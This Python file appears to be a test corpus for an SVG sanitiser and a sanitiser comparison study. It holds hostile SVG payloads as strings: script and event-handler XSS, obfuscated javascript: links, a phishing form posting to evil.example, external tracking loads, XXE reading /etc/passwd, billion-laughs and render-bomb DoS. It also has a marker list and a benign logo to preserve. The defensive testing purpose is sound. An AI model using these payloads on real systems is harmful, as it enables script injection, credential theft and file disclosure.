"""SVG test corpus for svgward/cli.py and for comparing sanitisers (docs/research/2026-11-23-svg-safety.md).

Every attack sample carries a marker (`MARKERS`) that must not survive a safe sanitiser: the research runner greps the
output for them, independently of svgward/cli.py's own parser. `BENIGN` is a themed, accessible logo whose features
(`BENIGN_FEATURES`) a sanitiser should keep. Kept as Python strings, not .svg files, so the svgo fixer hook never
rewrites them and nothing serves them.
"""

from __future__ import annotations

from typing import Final

NS: Final = 'xmlns="http://www.w3.org/2000/svg"'
XNS: Final = 'xmlns:xlink="http://www.w3.org/1999/xlink"'
# base64 of <svg xmlns="http://www.w3.org/2000/svg" id="x"><script>alert(1)</script></svg>
NESTED_SVG_B64: Final = (
    "PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIGlkPSJ4Ij48c2NyaXB0PmFsZXJ0KDEpPC9zY3JpcHQ+PC9zdmc+"
)
# base64 of <script>alert(1)</script>
HTML_B64: Final = "PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="

MARKERS: Final = (
    "alert",
    "evil.example",
    "passwd",
    "lol9",
    "data:text/html",
    "data:image/svg+xml",
    "<!entity",
    "javascript",
)

ATTACKS: Final[dict[str, str]] = {
    "script": f"<svg {NS}><script>alert(1)</script><rect width='10' height='10'/></svg>",
    "script-src": f"<svg {NS} {XNS}><script xlink:href='https://evil.example/x.js'/></svg>",
    "onload": f"<svg {NS} onload='alert(1)'><rect width='10' height='10'/></svg>",
    "prefixed-handler": (
        "<svg:svg xmlns:svg='http://www.w3.org/2000/svg'><svg:rect width='9' height='9' onmouseover='alert(1)'/></svg:svg>"
    ),
    "js-href": f"<svg {NS}><a href='javascript:alert(1)'><rect width='10' height='10'/></a></svg>",
    "js-xlink-obfuscated": (
        f"<svg {NS} {XNS}><a xlink:href='&#106;ava&#x09;script&#58;alert(1)'><rect width='10' height='10'/></a></svg>"
    ),
    "data-html-href": f"<svg {NS}><a href='data:text/html;base64,{HTML_B64}'><rect width='10' height='10'/></a></svg>",
    "foreignobject": (
        f"<svg {NS}><foreignObject width='200' height='100'><body xmlns='http://www.w3.org/1999/xhtml'>"
        "<form action='https://evil.example/login'><input name='password'/></form></body></foreignObject></svg>"
    ),
    "xhtml-iframe": f"<svg {NS}><iframe xmlns='http://www.w3.org/1999/xhtml' src='https://evil.example/'/></svg>",
    "external-image": f"<svg {NS}><image href='https://evil.example/track.png' width='10' height='10'/></svg>",
    "feimage": (
        f"<svg {NS}><filter id='f'><feImage href='https://evil.example/f.png'/></filter>"
        "<rect width='10' height='10' filter='url(#f)'/></svg>"
    ),
    "use-external": f"<svg {NS}><use href='https://evil.example/sprite.svg#a'/></svg>",
    "use-data-svg": f"<svg {NS}><use href='data:image/svg+xml;base64,{NESTED_SVG_B64}#x'/></svg>",
    "css-import": f"<svg {NS}><style>@import url('https://evil.example/x.css');</style></svg>",
    "css-escape": f"<svg {NS}><style>rect {{ fill: \\75 rl(https://evil.example/e.svg#p) }}</style><rect width='9' height='9'/></svg>",
    "css-font": (
        f"<svg {NS}><style>@font-face {{ font-family: x; src: url(https://evil.example/f.woff2) }}</style>"
        "<text font-family='x'>Hi</text></svg>"
    ),
    "style-attr-url": f"<svg {NS}><rect width='9' height='9' style='fill:url(https://evil.example/p.svg#p)'/></svg>",
    "fill-url-external": f"<svg {NS}><rect width='9' height='9' fill='url(https://evil.example/g.svg#g)'/></svg>",
    "smil-set-href": (
        f"<svg {NS}><a><set attributeName='href' to='javascript:alert(1)'/><rect width='9' height='9'/></a></svg>"
    ),
    "smil-animate-xlink": (
        f"<svg {NS} {XNS}><a xlink:href='#'><animate attributeName='xlink:href' values='javascript:alert(1)'/>"
        "<rect width='9' height='9'/></a></svg>"
    ),
    "xml-stylesheet": f"<?xml-stylesheet href='https://evil.example/s.css'?><svg {NS}><rect width='9' height='9'/></svg>",
    "xxe": (
        f"<?xml version='1.0'?><!DOCTYPE svg [<!ENTITY x SYSTEM 'file:///etc/passwd'>]><svg {NS}><text>&x;</text></svg>"
    ),
    "billion-laughs": (
        "<?xml version='1.0'?><!DOCTYPE svg [<!ENTITY lol0 'lol9'>"
        + "".join(f"<!ENTITY lol{i} '{f'&lol{i - 1};' * 10}'>" for i in range(1, 9))
        + f"]><svg {NS}><text>&lol8;</text></svg>"
    ),
}

# Not grep-checkable: a renderer DoS. A safe tool refuses or flattens them; svgward/cli.py reports `dos`.
DOS: Final[dict[str, str]] = {
    "use-bomb": (
        f"<svg {NS}><defs><rect id='a0' width='1' height='1'/>"
        + "".join(f"<g id='a{i}'>{''.join(f'<use href="#a{i - 1}"/>' for _ in range(10))}</g>" for i in range(1, 8))
        + "</defs><use href='#a7'/></svg>"
    ),
    "huge-size": f"<svg {NS} width='100000000' height='100000000'><rect width='100%' height='100%'/></svg>",
}

BENIGN: Final = f"""<svg {NS} {XNS} viewBox="0 0 64 64" role="img" aria-labelledby="t">
  <title id="t">Example mark</title>
  <!-- the gradient ids are read by a script -->
  <style>
    .ink {{ fill: #123456; }}
    @media (prefers-color-scheme: dark) {{ .ink {{ fill: #fedcba; }} }}
  </style>
  <defs>
    <linearGradient id="bg-start"><stop offset="0" stop-color="#fff"/><stop offset="1" stop-color="currentColor"/></linearGradient>
    <circle id="dot" r="4"/>
  </defs>
  <rect class="ink" width="64" height="64" rx="12" fill="url(#bg-start)"/>
  <use href="#dot" x="32" y="32"/>
  <a href="https://example.org/"><path d="M8 8h8v8z" fill="currentColor"/></a>
</svg>
"""

# feature -> substring the output must still contain
BENIGN_FEATURES: Final[dict[str, str]] = {
    "viewBox": 'viewBox="0 0 64 64"',
    "role=img": 'role="img"',
    "title": "Example mark",
    "dark-mode media": "prefers-color-scheme",
    "gradient id": "bg-start",
    "url(#id) fill": "url(#bg-start)",
    "local use": "#dot",
    "currentColor": "currentColor",
    "https link": "https://example.org/",
    "comment": "read by a script",
}
